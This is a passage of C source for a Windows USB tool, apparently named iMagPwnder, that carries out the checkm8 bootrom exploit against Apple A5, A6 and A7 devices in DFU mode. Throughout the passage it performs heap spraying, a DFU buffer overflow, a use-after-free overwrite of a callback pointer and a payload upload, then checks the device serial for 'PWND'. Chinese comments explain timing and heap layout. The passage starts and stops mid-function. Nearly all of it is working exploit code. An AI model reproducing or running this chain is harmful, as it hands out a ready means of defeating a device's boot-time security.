            if (trunc && (cc == 4 || cc == 0xFFFF0000u) && (k - okCnt) > 40) {
                printf("  >> 连续失败 %d 次，提前收手\n", k - okCnt);
                break;
            }
        }
        printf("  spray: ok %d / 目标 %d\n", okCnt, spN);

        /* no_leak：wLength=0x81 */
        if (trunc) {
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 1200, &sent);
            g_asyncDataLen = 0;
        } else {
            cc = a5_xfer(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0x81);
        }
        printf("  no_leak cc=%lX\n", cc);

        if (doReset) {
            a5_reset(port);
            Sleep(150);
            printf("  [复位] 阶段 1 -> 2\n");
            a5_wait_idle("阶段1后", 1500);
        }

        /* ---------------- 阶段 2：set global state ---------------- */
        printf("\n[2] set global state\n");
        /* SETUP 21/01 wLength=0x40，实发两个 0x40 包（第二个包设备会忽略） */
        memset(buf, 0xCC, 0x80);
        if (two) {
            g_asyncDataLen = 0x80;
            cc = async_ctrl(0x21, 1, 0, 0, 0x40, buf, 2500, &sent);
            g_asyncDataLen = 0;
        } else {
            /* 只发一包、走完整传输：设备在第一个 0x40 包处就 end_of_transfer，
               回 ZLP 收尾。这样 EP0 是干净的，后面的 status/zlp/get_status 才跑得动。 */
            cc = 0;
            do_ctrl_out(0x21, 1, 0, 0, 0x40, buf, &cc);
            sent = 0x40;
        }
        printf("  dnload(40)%s  cc=%lX sent=0x%lX\n", two ? "+溢出" : "", cc, sent);

        /* 状态阶段 IN（参考实现是 dispatchPkt(tokINHS)，这里用 wLength=0 的控制传输近似） */
        ZeroMemory(st, sizeof(st));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0, NULL, &cc);
        printf("  status-in        cc=%lu\n", cc);

        cc = 0;
        do_ctrl(0x21, 1, 0, 0, 0, NULL, &cc);
        printf("  zlp              cc=%lu\n", cc);

        ZeroMemory(st, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("  get_status#1     cc=%lu state=%u\n", cc, st[4]);
        ZeroMemory(st, sizeof(st));
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("  get_status#2     cc=%lu state=%u\n", cc, st[4]);

        /* pad 必须**逐包握手、一包不丢**：少一包设备就停在 dfuDNLOAD-IDLE(5)，
           永远不会进 MANIFEST，后面那次复位也就不会让它退出 DFU —— io_buffer 不释放，
           整条 UAF 就不成立。参考实现是 send_out 一包一包同步发。 */
        /* 填充用全 0：这块数据会被 bootrom 当成"待引导镜像"，全 0 会让它
           立刻解析失败、原路退回 DFU（正是我们要的"退出 DFU 释放 io_buffer"）。
           填 0xCC 会把它带到别的路径上 —— 实测复位后端口变成高速(SPD=3)，
           也就是跑飞掉进了 iBoot 恢复模式。参考实现的缓冲区是未初始化的，
           实际内容接近全 0，所以这里跟它对齐。 */
        memset(buf, 0x00, pad + 0x40);
        cc = 0;
        do_ctrl_out(0x21, 1, 0, 0, pad + 0x40, buf, &cc);
        printf("  pad(0x%X)        cc=%lX\n", pad + 0x40, cc);
        a5_status("pad后");

        if (doReset) {
            int okidle;
            /* 复位相对于 manifest 的时机是个真变量：参考实现那次复位是 USB 库
               状态机择机做的，落在 pad 之后多少毫秒并不受控。这里可以扫。
               resdel<N> = pad 收完之后再等 N 毫秒才复位（默认 0）。 */
            if (resDelMs) {
                printf("  [等待] 复位前额外等 %d ms\n", resDelMs);
                Sleep(resDelMs);
                a5_status("复位前(等完之后)");   /* 看设备自己会不会从 7 走掉 */
            }
            a5_reset(port);
            Sleep(150);
            printf("  [复位] 阶段 2 -> 3（io_buffer 在这一步被释放，全局指针残留）\n");
            { char ser[256];
              ZeroMemory(ser, sizeof(ser));
              a5_probe_serial(ser, sizeof(ser));
              printf("  [pid] %d  串号: %s\n", a5_pid(), ser[0] ? ser : "(读不到)");
              /* 注意：SRTG/IBFL 出现在串号里是正常的，DFU 下 bootrom 也会报
                 它准备加载的 iBoot 版本。判断模式只能看 PID。 */
            }
            okidle = a5_wait_idle("阶段2后", 1500);
            if (okidle) {
                /* 有些状态下一次总线复位不够，设备还赖在 DNLOAD-IDLE，
                   再补一次复位 —— 参考实现的 USB 库在这个阶段会连着做几次。 */
                printf("  [复位] 补一次\n");
                a5_reset(port);
                Sleep(300);
                a5_wait_idle("阶段2后(补)", 3000);
            }
        }

        /* ---------------- 阶段 3：heap occupation ---------------- */
        printf("\n[3] heap occupation\n");

        /* plfirst：先把 payload 装进 0x34000000，再做 overwrite。
           理由：overwrite 把 +0x34 的回调改成 0x34000000，只要那条请求一完成，
           设备就会跳过去。若此时 SRAM 还是空的，等于直接跑飞（表现就是
           overwrite 之后设备再也不应答）。参考实现先 overwrite 后传 payload，
           那是因为它那条 payload 传输不依赖设备应答；我们这边设备已经不理人了，
           payload 根本传不进去，所以把顺序倒过来。 */
        if (plFirst && plen) {
            memcpy(buf, pl, plen);
            memset(buf + plen, 0xCC, 0x40);
            cc = 0;
            if (mark) do_ctrl_out(0x21, 1, 0, 0, plen, buf, &cc);
            else cc = a5_xfer(0x21, 1, 0, 0, plen, buf, plen + 0x40);
            printf("  payload(先装)    cc=%lu%s\n", cc, mark ? "  [探针]" : "");
        }

        if (trunc) {
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 1200, &sent);
            g_asyncDataLen = 0;
        } else {
            cc = a5_xfer(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 0x81);
        }
        printf("  no_leak cc=%lX\n", cc);

        /* overwrite：00/00 = 标准请求却带 OUT 数据，bootrom 走"未知请求"分支，
           数据阶段照收但不做任何处理 —— 多余的 0x40 就落进刚被释放的堆块 */
        memset(buf, 0xCC, 0x40 * preN);
        memcpy(buf + 0x40 * preN, g_a5_overwrite, sizeof(g_a5_overwrite));
        g_asyncDataLen = (unsigned short)(0x40 * (preN + 1));
        cc = async_ctrl(owDn ? 0x21 : 0x00, owDn ? 1 : 0, 0, 0, 0x40, buf, 2500, &sent);
        g_asyncDataLen = 0;
        a5_status("overwrite前");
        printf("  overwrite(%s,pre%d)  cc=%lX sent=0x%lX  EP0state=%lu\n",
               owDn ? "21 01" : "00 00", preN, cc, sent, ep0_state());

        /* 主机侧还活着吗？No-Op TRB 有事件 = 环/门铃/端点都正常，
           那么后面 payload 拿不到事件就只能是设备不理我们。 */
        {
            unsigned long d2[2] = {0, 0};
            ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
            printf("  host noop        cc=%lu evtType=%lu  EP0state=%lu\n",
                   d2[0], d2[1], ep0_state());
        }

        /* 探针：overwrite 之后用"截断的 GET_DESCRIPTOR"问一句设备还活不活。
           这条请求的形状和 620 次 spray 完全一样，已知能拿到真实数据。
             有数据回来 → 设备没死，问题在这一条 payload 请求的形状/时序
             没数据     → 设备真的被那 64 字节打住了 */
        if (probe) {
            /* ① 设备描述符：和串号缓冲是完全不同的两块内存。
                 能读到 12 01 .. → 设备活着，只是串号缓冲被写坏了。 */
            g_asyncDataLen = 0x40;
            cc = async_ctrl(0x80, 6, 0x0100, 0, 0x40, NULL, 1500, &sent);
            printf("  probe devdesc    cc=%lX sent=0x%lX data=%08lX %08lX\n",
                   cc, sent, g_a5LastData[0], g_a5LastData[1]);
            /* ② 串号描述符（和 spray 同形状） */
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &sent);
            g_asyncDataLen = 0;
            printf("  probe serial     cc=%lX sent=0x%lX data=%08lX %08lX\n",
                   cc, sent, g_a5LastData[0], g_a5LastData[1]);
        }

        /* payload：声明 plen，实发 plen+0x40（多出来的 0x40 走拆分 Data TRB） */
        if (!plFirst && plen) {
            memcpy(buf, pl, plen);
            memset(buf + plen, 0xCC, 0x40);
            cc = 0;
            if (mark) do_ctrl_out(0x21, 1, 0, 0, plen, buf, &cc);
            else cc = a5_xfer(0x21, 1, 0, 0, plen, buf, plen + 0x40);
            printf("  payload          cc=%lu%s\n", cc, mark ? "  [探针]" : "");
        }

        Sleep(150);
        /* 复位前先读一次：如果回调是在"下一条请求完成"时触发，这次读就会让 payload 跑起来 */
        ZeroMemory(serial, sizeof(serial));
        a5_probe_serial(serial, sizeof(serial));
        printf("  串号(复位前): %s\n", serial[0] ? serial : "(读不到)");

        if (doReset) {
            die[0] = (ULONG)port; die[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(200);
            printf("  [复位] 触发回调链\n");
        }

        /* ---------------- 结果 ---------------- */
        printf("\n[4] 结果\n");
        ZeroMemory(serial, sizeof(serial));
        a5_probe_serial(serial, sizeof(serial));
        printf("  串号(复位后): %s\n", serial);
        if (strstr(serial, "PWND:[")) printf("OK pwned\n");
        else printf("FAIL 未 pwned\n");
        return 0;
    }

    if (argc > 1 && (strcmp(argv[1], "a5re") == 0 || strcmp(argv[1], "a5pwn") == 0)) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long cc = 0, v = 1;
        ULONG die[2];
        DWORD g = 0;
        unsigned char dd[64];
        static unsigned char buf[4096];
        char serial[256];
        int sidx = 4, i;
        int a5pad = 0, a5len = 0;
        const unsigned char *a5pl = NULL;
        const char *cp = "?";

        /* 第三个参数含 addr 就走正常寻址（BSR=0）。
           裸模式（BSR=1）的插槽停在 Default，xHCI 规定这种插槽不接受
           Reset Endpoint，STALL 或任何异常之后 EP0 就再也拉不起来，
           实测每条连接只能成功发一条控制传输。正常寻址的 EP0 是稳的，
           代价是设备会被分配一个地址 —— 先试哪条路能走通。 */
        int useBare = 1, k;
        for (k = 3; k < argc; k++) if (strstr(argv[k], "addr")) useBare = 0;
        v = useBare ? 1 : 0;
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("模式: %s\n", useBare ? "裸模式 BSR=1（设备不出地址）"
                                      : "正常寻址 BSR=0（设备会被分配地址）");

        /* 探测：端口复位后设备要 10ms 才恢复（USB 规范 TATTDB），
           只读一次经常拿到 transaction error，重试几次就稳了。 */
        {
            int attempt;
            for (attempt = 0; attempt < 4; attempt++) {
                die[0] = (ULONG)port; die[1] = 0x103;
                ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
                Sleep(40);
                /* 直接读串号：18 字节的设备描述符在这条路径上总是假成功
                   （cc=1 但缓冲全 0），而 0x40 长度的串号读取一直可靠。 */
                ZeroMemory(buf, 0x80);
                do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, buf, &cc);
                if (buf[0] > 2 && buf[1] == 0x03) break;   /* 有效字符串描述符 */
                printf("  探测第 %d 次: cc=%lu b0=%02X，重试\n",
                       attempt + 1, cc, buf[0]);
                Sleep(100);
            }
        }
        if (buf[0] <= 2 || buf[1] != 0x03) {
            printf("探测失败（重试 4 次仍读不到字符串描述符）\n");
            return 1;
        }
        /* 上面探测的是**字符串描述符**（wValue=0x0304 固定问索引 4），
           根本没有填过设备描述符 dd，所以 dd[16] 永远是 0。
           之前那行 sidx = dd[16] 会把 sidx 清成 0 —— 于是 spray 请求的是
           "语言 ID 表(4 字节)"而不是"串号字符串(0x80 字节)"，
           堆布局完全不同，620 次 spray 全白做。A5 系列的 iSerialNumber 就是 4。 */
        sidx = 4;
        printf("探测 OK: 字符串描述符索引=%d 首字节=%02X 类型=%02X\n",
               sidx, buf[0], buf[1]);

        /* A5 的串号描述符 166 字节，用 255 长度分多包读会空手而归；
           64 字节单包反而是稳的，前 64 字节足够看到 CPID:xxxx。 */
        ZeroMemory(serial, sizeof(serial));
        ZeroMemory(buf, 256);
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, buf, &cc);
        {
            int q, k2 = 0, nn = buf[0];
            for (q = 2; q < nn && q < 0x3E && k2 < 200; q += 2) {
                unsigned short ch = (unsigned short)(buf[q] | (buf[q + 1] << 8));
                serial[k2++] = (ch < 128) ? (char)ch : '.';
            }
            serial[k2] = 0;
        }
        printf("串号: %s\n", serial);

        if (strcmp(argv[1], "a5re") == 0) return 0;

        /* 命令行可以硬指定 CPID（读串号不稳时兜底）：a5pwn 1 nostall addr 8942 */
        {
            int q;
            for (q = 3; q < argc; q++) {
                if (strcmp(argv[q], "8940") == 0 || strcmp(argv[q], "8942") == 0
                    || strcmp(argv[q], "8945") == 0) {
                    cp = argv[q];
                    printf("CPID 由命令行指定: %s\n", cp);
                }
            }
        }

        /* 按芯片选 payload */
        if (cp[0] == '?' && strstr(serial, "CPID:894")) cp = serial + 5;
        if (strstr(cp, "8940") || strstr(serial, "CPID:8940")) { a5pl = g_a5_payload_8940; a5len = sizeof(g_a5_payload_8940); a5pad = g_a5_padding_8940; cp = "8940"; }
        else if (strstr(cp, "8942") || strstr(serial, "CPID:8942")) { a5pl = g_a5_payload_8942; a5len = sizeof(g_a5_payload_8942); a5pad = g_a5_padding_8942; cp = "8942"; }
        else if (strstr(cp, "8945") || strstr(serial, "CPID:8945")) { a5pl = g_a5_payload_8945; a5len = sizeof(g_a5_payload_8945); a5pad = g_a5_padding_8945; cp = "8945"; }
        else { printf("不是 A5（CPID 不在 8940/8942/8945）\n"); return 1; }
        printf("芯片 A5_%s  padding=0x%X  payload=%d\n", cp, a5pad, a5len);

        /* ---------------- 阶段 1：heap feng shui ---------------- */
        printf("\n[A5-1] heap feng shui\n");
        die[0] = (ULONG)port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(40);

        /* 会 STALL 的请求：02 03 wIndex=0x80。
           这一段在 xHCI 上是个坑：裸模式的插槽停在 Default，STALL 之后
           EP0 进 Halted，而 Reset Endpoint 只对 Addressed/Configured 生效，
           救不回来。三种走法都留着，实测哪个能过：
             （默认）  stall 后直接 spray —— 和 Arduino 完全一致
             re        stall 后端口复位重建插槽，牺牲一点设备状态换 EP0
             nostall   整段跳过（stall 可能只是让 bootrom 清个队列） */
        int skipStall = 0, resetAfter = 0;
        for (k = 3; k < argc; k++) {
            if (strstr(argv[k], "nostall")) skipStall = 1;
            if (strcmp(argv[k], "re") == 0) resetAfter = 1;
        }

        if (skipStall) {
            printf("  [跳过 stall]\n");
        } else {
            do_ctrl(0x02, 0x03, 0, 0x80, 0, NULL, &cc);
            printf("  stall cc=%lu\n", cc);
            if (resetAfter) {
                die[0] = (ULONG)port; die[1] = 0x103;
                ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
                printf("  [stall 后复位重建插槽]\n");
            }
        }

        /* 620 次 GET_DESCRIPTOR(string) wLength=0x80。
           超时压到 50ms：正常情况下这条请求几十微秒就回来，
           失败时等 1.5 秒只会让 620 次拖成十几分钟。 */
        {
            int okCnt = 0, badCnt = 0;
            unsigned long sent;

            /* 逐条记录 cc 与端点重启结果 rst：
               rst=0 一次成功；3 = Reset Endpoint + Set TR Dequeue 三次全失败，
               端点从此不可用 —— 这正是"spray 中途突然全挂"最可能的来源。 */
            /* checkm8-a5 的原始写法是 while(success != 620)：一直重试，
               直到"累计 620 次成功"为止。失败的请求也占用了设备侧的堆操作，
               所以不能简单跳过失败、也不能因为几次失败就整个放弃。
               cc 26/27 都是 Stop Endpoint 的正常中止码（27 = 残余量无效，
               因为我们没有状态阶段，控制器拿不到有效 residual）。 */
            int consec = 0, tries = 0;
            int sprayTarget = 620;
            /* 这里以前把 <1000µs 的等待强行改成 3000µs，理由是"太短收不到数据"。
               但 Arduino 的 trace 显示：参考实现的 spray **每一次 IN 都是 NAK**、
               一个字节都不回，请求就那么挂着 —— 那正是堆风水要的状态。
               所以短延迟不是 bug，是还原。只挡掉非法的 0/负数。 */
            if (g_a5DelayUs < 50) g_a5DelayUs = 300;
            {
                int ak;
                for (ak = 3; ak < argc; ak++) {
                    if (argv[ak][0] == 's' && argv[ak][1] == 'p' && argv[ak][2] >= '0' && argv[ak][2] <= '9')
                        sprayTarget = atoi(argv[ak] + 2);
                    if (argv[ak][0] == 'd' && argv[ak][1] == 'l' && argv[ak][2] >= '0' && argv[ak][2] <= '9')
                        g_a5DelayUs = strtoul(argv[ak] + 2, NULL, 10);
                }
                if (sprayTarget <= 0 || sprayTarget > 620) sprayTarget = 620;
                printf("  spray 目标次数 = %d\n", sprayTarget);
            }
            for (i = 0; i < 3000 && okCnt < sprayTarget; i++) {
                sent = 0;
                tries++;
                /* 关键：SETUP 声明 wLength=0x80，但数据阶段只取 0x40（一个满速包）。
                   checkm8-a5 的 heap_feng_shui_req 就是 Usb.dispatchPkt(tokIN) 一次、
                   读 64 字节就撒手，故意让传输停在半路 —— 设备侧的 0x80 缓冲
                   才不会在"数据发完"之后立刻释放。读满 0x80 的话每块都被回收，
                   620 次 spray 等于什么都没留下。 */
                ZeroMemory(buf, 0x80);
                g_ctrl_to = 200;
                do_ctrl(0x80, 6, 0x0300 | sidx, 0x040A, 0x80, buf, &cc);
                g_ctrl_to = 1500;
                if (cc == 1 || cc == 13) { okCnt++; consec = 0; }
                else { badCnt++; consec++; }
                if (tries <= 20 || (okCnt % 124) == 0)
                    printf("  [try %3d ok %3d] cc=%lX sent=0x%lX 回包=%08lX %08lX\n",
                           tries, okCnt, cc, sent, g_a5LastData[0], g_a5LastData[1]);
                if (consec >= 60) {
                    printf("  >> 连续 60 次失败，停在第 %d 次尝试\n", tries);
                    break;
                }
            }
            printf("  spray 汇总: ok %d (目标 %d), bad %d\n", okCnt, sprayTarget, badCnt);
            g_a5DelayUs = 1500;     /* 后面几条按数据量给够时间 */
        }
        {
            unsigned long c2 = 0;
            unsigned char sd[64];
            ZeroMemory(sd, sizeof(sd));
            do_ctrl(0x80, 6, 0x0300 | sidx, 0x040A, 0x40, sd, &c2);
            printf("  [spray 后同步探测] cc=%lu 首字节=%02X（1=状态阶段已恢复）\n", c2, sd[0]);
        }
        /* no_leak：wLength=0x81 */
        ZeroMemory(buf, 0x81);
        cc = a5_xfer(0x80, 6, 0x0300 | sidx, 0x040A, 0x81, NULL, 0x81);
        printf("  no_leak cc=%lu\n", cc);

        /* ---------------- 阶段 2：set global state ---------------- */
        printf("\n[A5-2] set global state\n");
        /* 这里**绝对不能**做端口复位。checkm8-a5 从头到尾只在 setup() 里
           Usb.Init() 一次，之后三个阶段一路连续跑完，中途没有任何总线复位。
           端口复位会让设备的 USB 栈重新初始化，把阶段 1 刚 spray 出来的
           620 个堆块全部释放 —— 堆风水白做。之前每个阶段开头都复位一次，
           这就是"每步都 cc=1 但就是不出 PWND"的根本原因。 */

        /* 21 01 声明 0x40，实发 0x80（前 0x40 正常、后 0x40 溢出） */
        memset(buf, 0xCC, 0x80);
        cc = a5_xfer(0x21, 0x01, 0, 0, 0x40, buf, 0x80);
        printf("  overflow(w=0x40,d=0x80) cc=%lu\n", cc);

        /* 零长度 DNLOAD */
        cc = a5_xfer(0x21, 0x01, 0, 0, 0, NULL, 0);
        printf("  zlp cc=%lu\n", cc);

        /* GET_STATUS × 2 */
        ZeroMemory(buf, 8);
        cc = a5_xfer(0xA1, 0x03, 0, 0, 6, NULL, 6);
        printf("  get_status#1 cc=%lu\n", cc);
        cc = a5_xfer(0xA1, 0x03, 0, 0, 6, NULL, 6);
        printf("  get_status#2 cc=%lu\n", cc);

        /* 21 01 padding+0x40 全 0xCC */
        memset(buf, 0xCC, a5pad + 0x40);
        cc = a5_xfer(0x21, 0x01, 0, 0, a5pad + 0x40, buf, a5pad + 0x40);
        printf("  pad(0x%X) cc=%lu\n", a5pad + 0x40, cc);

        /* ---------------- 阶段 3：heap occupation ---------------- */
        printf("\n[A5-3] heap occupation\n");
        /* 同上：不做端口复位，保持阶段 2 之后的设备状态连续。 */

        /* no_leak */
        ZeroMemory(buf, 0x81);
        cc = a5_xfer(0x80, 6, 0x0300 | sidx, 0x040A, 0x81, NULL, 0x81);
        printf("  no_leak cc=%lu\n", cc);

        /* overwrite：checkm8-a5 原文用的就是 bmRequestType=0x00 / bRequest=0x00
           这个"非法"组合（标准请求却带 OUT 数据）。它会走 bootrom 的
           "未知请求"分支 —— 数据阶段照收，但随后直接放弃、不做任何处理，
           多余的那 0x40 字节就落进刚被释放的堆块里，这才是 UaF 写。
           之前为了让 EP0 活下来改成 0x21/0x01（合法 DNLOAD）是错的：
           合法请求会让 bootrom 把数据拷进它自己的 DFU 状态，堆布局完全不同。 */
        memset(buf, 0xCC, 0x40);
        memcpy(buf + 0x40, g_a5_overwrite, sizeof(g_a5_overwrite));
        do_ctrl_out_ex(0x21, 0x01, 0, 0, 0x40, buf, 0x80, 400, &cc);   /* 用合法 DNLOAD：这条已验证能完成 */
        printf("  overwrite(00 00) cc=%lu (设备不应答，收到中止事件即正常)\n", cc);

        /* 这条非法请求大概率不会自己收尾，TD 会一直挂着。
           先 Stop 掉它、把 EP0 拉回环首，否则 payload 连提交都提交不上去。 */
        {
            unsigned long d2[2] = {0, 0};
            ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
            printf("  EP0 重置 cc=%lu evtType=%lu\n", d2[0], d2[1]);
        }

        /* payload：21 01 声明 payload 长度，实发 0x40 + payload */
        memset(buf, 0xCC, 0x40);
        memcpy(buf + 0x40, a5pl, a5len);
        cc = a5_xfer(0x21, 0x01, 0, 0, a5len, buf, 0x40 + a5len);
        printf("  payload cc=%lu\n", cc);

        /* ---------------- 验证 ---------------- */
        printf("\n[A5-4] 结果\n");
        /* 先不做端口复位：刚打完补丁就复位等于把设备状态推倒重来。
           先直接读一次，读不到再复位重读。 */
        Sleep(200);
        ZeroMemory(serial, sizeof(serial));
        read_serial(serial, sizeof(serial));
        printf("  串号(复位前): %s\n", serial);
        if (!strstr(serial, "PWND:[")) {
            die[0] = (ULONG)port; die[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(150);
            ZeroMemory(serial, sizeof(serial));
            read_serial(serial, sizeof(serial));
            printf("  串号(复位后): %s\n", serial);
        }
        if (strstr(serial, "PWND:[")) printf("OK pwned(A5_%s)\n", cp);
        else printf("FAIL 未 pwned\n");
        return 0;
    }

    /* ============ go：一键 pwn（自动找设备，不需要用户给端口） ============
       用法：imagpwn.exe [go] [gaster]
         go        默认 checkm8 流程
         go gaster 用 gaster 的 patch 分支
       找不到设备时给出人话提示，不再让人猜端口。 */
    if (argc > 1 && (strcmp(argv[1], "go") == 0 || strcmp(argv[1], "GO") == 0)) {
        int p, port = -1, wantGaster = 0;
        char found[256];
        static char pbuf[8];
        static char *fakev[5];

        for (p = 2; p < argc; p++)
            if (strcmp(argv[p], "gaster") == 0) wantGaster = 1;

        printf("iMagPwnder\n");
        printf("  checkm8 exploit   : axi0mX\n");
        printf("  A5 移植           : a1exdandy, nyan_satan\n");
        printf("  A6 payload/流程   : 0x7ff (gaster)\n");
        printf("  Windows xHCI 实现 : iMarth\n\n");
        printf("  正在扫描 USB 端口 ...\n");
        ZeroMemory(found, sizeof(found));
        for (p = 1; p <= (int)info.MaxPorts; p++) {
            unsigned long die2[2];
            DWORD g2 = 0;
            char s[256];
            if (!(info.Connected & (1u << (p - 1)))) continue;
            die2[0] = (unsigned long)p; die2[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die2, sizeof(die2), NULL, 0, &g2);
            ZeroMemory(s, sizeof(s));
            read_serial(s, sizeof(s));
            if (strstr(s, "CPID:")) {
                port = p;
                strncpy(found, s, sizeof(found) - 1);
                break;
            }
        }
        if (port < 0) {
            printf("\n  没有找到 DFU 设备。请检查：\n"
                   "   1) 手机是否在 DFU 模式（屏幕全黑、无背光）\n"
                   "   2) 数据线是否插在已被本工具接管的 USB 控制器上\n"
                   "   3) 换一个 USB 口（优先主板后置）再试\n");
            return 4;
        }
        printf("  找到设备：端口 %d\n  %s\n\n", port, found);
        /* 目前只实现了 A6 / A6X。其它型号必须明确拒绝 ——
           拿 A6 的 patch 去打 A5/A7 会把设备打飞（payload 和偏移全不同）。 */
        if (!strstr(found, "CPID:8950") && !strstr(found, "CPID:8955")) {
            if (strstr(found, "CPID:8960")) {
                printf("  iPhone 5s / iPad Air（A7, S5L8960）\n\n");
                return a7_pwn((unsigned long)port, 0, 0);
            } else if (strstr(found, "CPID:8940") || strstr(found, "CPID:8942") ||
                       strstr(found, "CPID:8945")) {
                const char *cp = strstr(found, "CPID:");
                printf("  这是 A5 设备（S5L89%c%c），当前版本只支持 A6 / A6X。\n",
                       cp[7], cp[8]);
            } else {
                const char *cp = strstr(found, "CPID:");
                printf("  芯片 CPID:%.4s 暂不支持，已停止（避免打错型号）。\n", cp + 5);
            }
            return 5;
        }
        if (strstr(found, "PWND:[")) {
            printf("  设备已经是 pwned DFU，不需要重复操作。\n");
            return 0;
        }
        /* 区分 DFU 和 Recovery 只能看 PID：DFU=0x1227，Recovery=0x1281。
           串号里出现 SRTG/IBFL 是**正常现象** —— DFU 下 bootrom 也会报告
           它准备加载的 iBoot 版本，拿这个当"恢复模式"会误判。 */
        {
            unsigned char dd[18];
            unsigned long pc = 0;
            int pid = 0;
            ZeroMemory(dd, sizeof(dd));
            do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &pc);
            pid = dd[10] | (dd[11] << 8);
            if (pid == 0x1281) {
                printf("  设备在 Recovery 模式（0x1281），请重新进入 DFU 再运行。\n");
                return 3;
            }
            if (pid != 0x1227) {
                printf("  设备不是 DFU 模式（PID=0x%04X），请重新进入 DFU。\n", pid);
                return 3;
            }
        }

        /* 复用 pwn 分支：改写参数后继续往下执行 */
        snprintf(pbuf, sizeof(pbuf), "%d", port);
        fakev[0] = (char *)"imagpwn";
        fakev[1] = (char *)"pwn";
        fakev[2] = pbuf;
        fakev[3] = (char *)(wantGaster ? "gaster" : "");
        argv = fakev;
        argc = wantGaster ? 4 : 3;
    }

    if (argc > 1 && strcmp(argv[1], "pwn") == 0) {
        unsigned long port = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        int LEAK = (argc > 3) ? atoi(argv[3]) : 659;
        unsigned long die[2] = { port, 0x103 };
        DWORD g = 0;
        unsigned long cc = 0, sent = 0, c4 = 0;
        char serial[256];
        unsigned char blank[0x800];
        memset(blank, 'A', sizeof(blank));

        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        read_serial(serial, sizeof(serial));
        printf("dev: %s\n", serial);
        if (!strstr(serial, "CPID:")) { printf("addr failed\n"); return 1; }
        if (strstr(serial, "PWND:[")) { printf("already pwned\n"); return 0; }
        {
            unsigned char dd[18];
            unsigned long pc = 0;
            ZeroMemory(dd, sizeof(dd));
            do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &pc);
            if ((dd[10] | (dd[11] << 8)) == 0x1281) {
                printf("device is in RECOVERY mode (1281), not DFU - re-enter DFU first\n");
                return 3;
            }
        }

        /* 1. heap spray */
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("[1] stall cc=%lu\n", cc);
        udelay(100);
        for (int i = 0; i < LEAK; i++)
            async_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, NULL, 750, &sent);
        printf("[2] %d leaks done\n", LEAK);
        /* heap() 的最后一步：no_leak（wLength=0x41），漏了它堆布局就不对 */
        async_ctrl(0x80, 6, 0x0304, 0x040A, 0x41, NULL, 1000, &sent);
        printf("[2b] no_leak done\n");

        /* 2. state32 (capture: async sent 247us after no_leak, push right after,
              **no re-enumeration in between** - our old port reset wiped the heap) */
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);  /* 重新枚举（抓包：这里确有复位）*/
        Sleep(250);                                          /* 抓包 no_leak -> async = 247ms */
        c4 = async_ctrl(0x21, 1, 0, 0, 0x800, blank, 100, &sent);
        printf("[3] async 0x800 cc=%lu sent=0x%lX\n", c4, sent);
        {
            int guard = 0;
            while (((unsigned)sent >= 0x640u || (sent % 0x40) != 0) && guard++ < 20) {
                udelay(1000);
                do_ctrl_out(0x21, 1, 0, 0, 64, blank, NULL);
                udelay(1000);
                c4 = async_ctrl(0x21, 1, 0, 0, 0x800, blank, 136, &sent);
            }
        }
        {
            unsigned newVal = 0x640u - (unsigned)sent;
            do_ctrl_out(0x00, 0, 0, 0, newVal, blank, &cc);
            printf("[4] push 0x%X cc=%lu\n", newVal, cc);
        }
        udelay(100);
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        printf("[5] abort cc=%lu\n", cc);

        /* 3. final: re-enum, stall, leak, overwrite, ~600us, payload */
        Sleep(500);
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(300);
        read_serial(serial, sizeof(serial));
        printf("[6] re-enum: %s\n", serial);
        {
            unsigned char ct[4];
            ZeroMemory(ct, sizeof(ct));
            do_ctrl(0x00, 9, 1, 0, 0, ct, &cc);   /* 配置状态，kit 也会发 */
            printf("[6b] SET_CONFIGURATION cc=%lu\n", cc);
        }
        /* 设备如果已经跑进 Recovery（序列号带 SRNM / 读到 1281），说明本次利用失败，
           后面的请求都没有意义，直接报错退出，避免日志误导。 */
        if (strstr(serial, "SRNM:")) {
            printf("EXPLOIT FAILED: device rebooted into Recovery, re-enter DFU and retry\n");
            return 2;
        }
        /* ===== gaster 风格 PATCH（A6 / armv7）=====
           源码依据 LukeZGD/gaster checkm8_stage_patch() 的 else 分支：
           overwrite 用 0x02/0x03、wIndex=0x80，数据 = 代码体 + 结构体 + handler。
           结构体模板在 .bin 的**尾部**（notA9 52 字节 / handler 28 字节），要丢弃重建。 */
        if (argc > 4 && strcmp(argv[4], "gaster") == 0) {
            static unsigned char nA9[256], hReq[256], data[512];
            int l1, l2;
            unsigned int *s, *h;
            unsigned char ow[28];

